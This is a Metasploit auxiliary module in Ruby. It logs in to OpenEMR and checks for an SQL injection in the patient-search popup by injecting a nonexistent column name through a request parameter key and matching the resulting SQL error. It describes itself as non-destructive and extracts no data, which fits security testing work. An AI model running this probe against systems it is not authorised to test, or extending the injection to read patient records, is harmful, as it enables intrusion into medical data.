##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Patient Search SQL Injection via Parameter Key',
        'Description' => %q{
          OpenEMR prior to 8.0.0.3 is affected by an authenticated SQL injection in
          interface/new/new_search_popup.php. The script builds its query from request
          parameter keys: the 'mf_' prefix is stripped from a key and the remainder is
          used as a column identifier without being validated against the real columns
          of the table.

          This module authenticates to OpenEMR and performs a non-destructive,
          error-based differential check. A request with a valid column key must not
          raise an SQL error, while a request with a unique, nonexistent column key must
          raise an 'Unknown column' error naming that marker. No data is extracted from
          or modified in the database.
        },
        'Author' => [
          'Rezwanul Haque', # Proof of concept synthesized from the patch commit
          'AMENDER' # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-29187']
        ],
        'DisclosureDate' => 'Mar 25, 2026',
        'DefaultOptions' => {
          'RPORT' => 80,
          'SSL' => false
        },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGET_URI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'The OpenEMR username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [true, 'The OpenEMR password to authenticate with', '']),
        OptString.new('SITE', [true, 'The OpenEMR site identifier', 'default']),
        OptString.new('BASELINE_COLUMN', [true, 'A valid patient_data column used for the benign request', 'fname']),
        OptString.new('MARKER', [true, 'A nonexistent column name used as the injected marker', 'amndrXcol'])
      ]
    )
  end

  def base_uri(*parts)
    normalize_uri(datastore['TARGET_URI'], *parts)
  end

  # Keep the current cookies unless the response rotates the session.
  def refresh_cookies(res, cookies)
    fresh = res.get_cookies
    fresh.to_s.empty? ? cookies : fresh
  end

  # Returns a reason string if the response is not from a valid authenticated session.
  def session_failure(res)
    location = res.headers['Location'].to_s
    body = res.body.to_s

    return 'redirected to the login page' if location.include?('login_screen.php')
    return 'the response references the login page (session not authenticated)' if body.include?('login_screen.php')
    return 'the site ID is missing from the session' if body.match?(/Site ID is missing/i)
    return 'the session timed out' if body.match?(/session[\s_-]*timeout/i)

    nil
  end

  # Resolves the post-login redirect into a path and query on the target host.
  def parse_redirect(location)
    login_url = "http://localhost#{base_uri('interface', 'main', 'main_screen.php')}"
    uri = URI.join(login_url, location)
    [uri.path, uri.query]
  rescue URI::Error
    nil
  end

  # Performs the two-phase OpenEMR login. Returns the session cookies, or nil on failure.
  def login
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => base_uri('interface', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    unless res
      print_error('[-] No response from the target while requesting the login page')
      return nil
    end

    cookies = res.get_cookies

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => base_uri('interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('[-] No response from the target to the login request')
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("[-] Unexpected HTTP status #{res.code} in response to the login request")
      return nil
    end

    location = res.headers['Location'].to_s
    if [location, res.body.to_s].any? { |s| s.include?('login_screen.php') || s.include?('error=1') }
      print_error('[-] Authentication failed: check USERNAME, PASSWORD and SITE')
      return nil
    end

    unless location.include?('token_main')
      print_error('[-] Authentication failed: the login response did not provide a token_main redirect')
      return nil
    end

    cookies = refresh_cookies(res, cookies)

    path, query = parse_redirect(location)
    if path.to_s.empty? || query.to_s.empty?
      print_error('[-] Could not parse the post-login redirect')
      return nil
    end

    # The session is only authenticated once the token_main URL has been fetched.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => path,
      'query' => query,
      'cookie' => cookies
    )
    unless res
      print_error('[-] No response from the target while finalizing the session')
      return nil
    end

    if res.headers['Location'].to_s.include?('login_screen.php') || res.body.to_s.match?(/Site ID is missing/i)
      print_error('[-] Failed to finalize the authenticated session')
      return nil
    end

    refresh_cookies(res, cookies)
  end

  # Sends a patient search whose parameter key carries the given column identifier.
  def search_by_column(column, cookies)
    send_request_cgi(
      'method' => 'GET',
      'uri' => base_uri('interface', 'new', 'new_search_popup.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        "mf_#{column}" => 'a'
      }
    )
  end

  # Sends a search and validates the session. Returns the response, or nil on failure.
  def checked_search(label, column, cookies)
    res = search_by_column(column, cookies)
    unless res
      print_error("[-] No response from the target to the #{label} request")
      return nil
    end

    reason = session_failure(res)
    if reason
      print_error("[-] The #{label} request failed: #{reason}")
      return nil
    end

    vprint_status("The #{label} request (mf_#{column}) returned HTTP #{res.code}, #{res.body.to_s.length} bytes")
    res
  end

  def run
    marker = datastore['MARKER'].to_s
    baseline_column = datastore['BASELINE_COLUMN'].to_s

    unless [marker, baseline_column].all? { |c| c.match?(/\A[A-Za-z][A-Za-z0-9_]{0,63}\z/) }
      print_error('[-] MARKER and BASELINE_COLUMN must be plain column identifiers (letters, digits, underscores)')
      return
    end

    if marker.casecmp?(baseline_column)
      print_error('[-] MARKER and BASELINE_COLUMN must be different')
      return
    end

    print_status("Authenticating to OpenEMR as #{datastore['USERNAME']}")
    cookies = login
    return if cookies.nil?

    print_good("[+] Authenticated as #{datastore['USERNAME']}")

    print_status("Sending the baseline request with the valid column key mf_#{baseline_column}")
    baseline = checked_search('baseline', baseline_column, cookies)
    return if baseline.nil?

    if baseline.body.to_s.match?(/Unknown column|SQL syntax|Query Error/i)
      print_error('[-] The baseline request already raises an SQL error, so the differential check is inconclusive')
      return
    end

    cookies = refresh_cookies(baseline, cookies)

    print_status("Sending the injected request with the nonexistent column key mf_#{marker}")
    injected = checked_search('injected', marker, cookies)
    return if injected.nil?

    # The error must name the injected marker; a status code or generic error is not proof.
    evidence = injected.body.to_s[/Unknown column[^<\r\n]{0,40}?#{Regexp.escape(marker)}[^<\r\n]{0,120}/i]
    unless evidence
      print_error("[-] Not confirmed: no 'Unknown column' SQL error naming #{marker} was returned (target is likely patched)")
      return
    end

    evidence = evidence.strip
    print_good("[+] SQL injection via parameter key confirmed: #{evidence}")
    print_good("[+] The benign key mf_#{baseline_column} raised no SQL error, the injected key mf_#{marker} did")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: name,
      refs: references,
      info: "Injected column identifier via parameter key mf_#{marker}: #{evidence}"
    )
  end
end